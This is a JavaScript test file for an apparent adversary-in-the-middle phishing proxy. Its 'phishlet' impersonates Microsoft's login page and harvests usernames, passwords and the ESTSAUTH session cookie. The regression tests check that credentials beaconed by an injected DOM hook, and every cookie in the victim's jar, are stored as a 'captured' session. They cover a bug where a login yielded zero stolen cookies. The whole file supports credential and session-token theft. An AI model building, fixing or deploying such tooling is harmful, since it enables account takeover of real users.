'use strict';

// Regression: logging in captured NO cookies.
//
// The DOM hook beacons the credentials on click. By the time the real form POST
// arrives, those values are already stored, so persistHits() returns 0 - and the
// old code returned early before snapshotting the jar or writing the cookie
// captures. A successful login therefore produced a session with a username and
// zero cookies.

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { ProxyServer, compilePhishlet } = require('../src/main/proxy/server');
const { openDb } = require('../src/main/db');

const DOC = {
  name: 'microsoft',
  base_domain: 'sable.test',
  proxy_hosts: [{ orig_sub: 'login', domain: 'microsoftonline.com', phish_sub: 'login', landing: '/common/login' }],
  auth_urls: ['/common/login'],
  capture: [
    { name: 'username', kind: 'credential', where: 'body_form', path: 'loginfmt' },
    { name: 'password', kind: 'credential', where: 'body_form', path: 'passwd' },
    { name: 'username', kind: 'credential', where: 'body_json', path: 'username' },
    { name: 'password', kind: 'credential', where: 'body_json', path: 'password' },
    { name: 'ESTSAUTH', kind: 'cookie', where: 'cookie', path: 'ESTSAUTH' }
  ],
  cloak: { enabled: false }
};

function tmpDb() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-nocookie-'));
  return openDb(path.join(dir, 't.sqlite'));
}

function server(db) {
  const s = new ProxyServer({
    db,
    certDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sable-certs-')),
    phishlets: [compilePhishlet(DOC)]
  });
  return s;
}

test('beacon-then-form-post still snapshots cookies', async () => {
  const db = tmpDb();
  const s = server(db);
  const phishlet = s.phishlets[0];
  const sessionId = 'sess-beacon';
  db.ensureSession({ sessionId, phishlet: 'microsoft', host: 'login.sable.test', at: Date.now() });
  const jar = s.jars.get(sessionId);

  // 1. The DOM hook beacons the credentials (this happens first, on click).
  const beaconHit = { sessionId, phishlet: phishlet.name, record: {} };
  s.persistHits(
    [{ name: 'username', kind: 'credential', value: 'alice@contoso.com', source: 'body_json' }],
    { sessionId, phishlet, record: { url: '/', method: 'POST' }, source: 'beacon' }
  );

  // The up-link answers and sets ESTSAUTH, which lands in the jar.
  jar.store('ESTSAUTH=secretvalue; Path=/; Secure; HttpOnly', {
    baseDomain: 'sable.test', phishHost: 'login.sable.test',
    origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com']
  });

  // 2. The real form POST arrives with the SAME values -> deduped to zero.
  const req = { method: 'POST', url: '/common/login', headers: { 'content-type': 'application/x-www-form-urlencoded' } };
  s.captureFromRequest(phishlet, req, 'loginfmt=alice%40contoso.com&passwd=Hunter2%21',
    { url: '/common/login', method: 'POST' }, { sessionId, jar, host: 'login.sable.test' });

  const detail = db.getSession(sessionId);
  assert.ok(detail.snapshots.length >= 1, 'a snapshot must exist even though creds were deduped');
  assert.strictEqual(detail.snapshots[detail.snapshots.length - 1].cookies.length, 1);
  const cookieNames = detail.captures.filter((c) => c.kind === 'cookie').map((c) => c.name);
  assert.deepStrictEqual(cookieNames, ['ESTSAUTH'], 'the cookie capture must be written');
  assert.strictEqual(detail.status, 'captured');
  db.close();
  await s.stop();
});

test('a response that sets cookies snapshots without any credential hit', async () => {
  const db = tmpDb();
  const s = server(db);
  const phishlet = s.phishlets[0];
  const sessionId = 'sess-cookie-only';
  db.ensureSession({ sessionId, phishlet: 'microsoft', host: 'login.sable.test', at: Date.now() });
  const jar = s.jars.get(sessionId);

  jar.store('ESTSAUTH=v; Path=/; Secure', {
    baseDomain: 'sable.test', phishHost: 'login.sable.test',
    origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com']
  });
  assert.strictEqual(s.snapshotSession(sessionId, phishlet, 'response-cookies'), true);
  // Identical jar again -> no duplicate snapshot.
  assert.strictEqual(s.snapshotSession(sessionId, phishlet, 'response-cookies'), false);
  assert.strictEqual(db.getSession(sessionId).snapshots.length, 1);
  db.close();
  await s.stop();
});

test('an empty jar never writes a snapshot', async () => {
  const db = tmpDb();
  const s = server(db);
  db.ensureSession({ sessionId: 's', phishlet: 'microsoft', host: 'h', at: Date.now() });
  assert.strictEqual(s.snapshotSession('s', s.phishlets[0], 'auth'), false);
  assert.strictEqual(db.getSession('s').snapshots.length, 0);
  db.close();
  await s.stop();
});

// The reported bug: a healthy Microsoft jar is mostly cookies the phishlet does
// not name (esctx, fpc, MSPRequ, ...). Counting only declared names made the
// session card read "0 cookies" while the snapshot held ten.
test('every jar cookie is captured and counted, not only declared ones', async () => {
  const db = tmpDb();
  const s = server(db);
  const phishlet = s.phishlets[0];
  db.ensureSession({ sessionId: 'sess-undenominated', phishlet: 'microsoft', host: 'login.sable.test', at: Date.now() });
  const jar = s.jars.get('sess-undenominated');
  const ctx = { baseDomain: 'sable.test', phishHost: 'login.sable.test', origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com'] };
  jar.store('esctx=abc; Path=/; Secure', ctx);
  jar.store('fpc=xyz; Path=/; Secure; HttpOnly', ctx);
  jar.store('ESTSAUTH=declared; Path=/; Secure', ctx);

  assert.strictEqual(s.snapshotSession('sess-undenominated', phishlet, 'response-cookies'), true);
  const detail = db.getSession('sess-undenominated');
  const cookieNames = detail.captures.filter((c) => c.kind === 'cookie').map((c) => c.name).sort();
  assert.deepStrictEqual(cookieNames, ['ESTSAUTH', 'esctx', 'fpc']);
  assert.strictEqual(detail.cookie_count, 3, 'the card count must reflect the real jar');
  db.close();
  await s.stop();
});
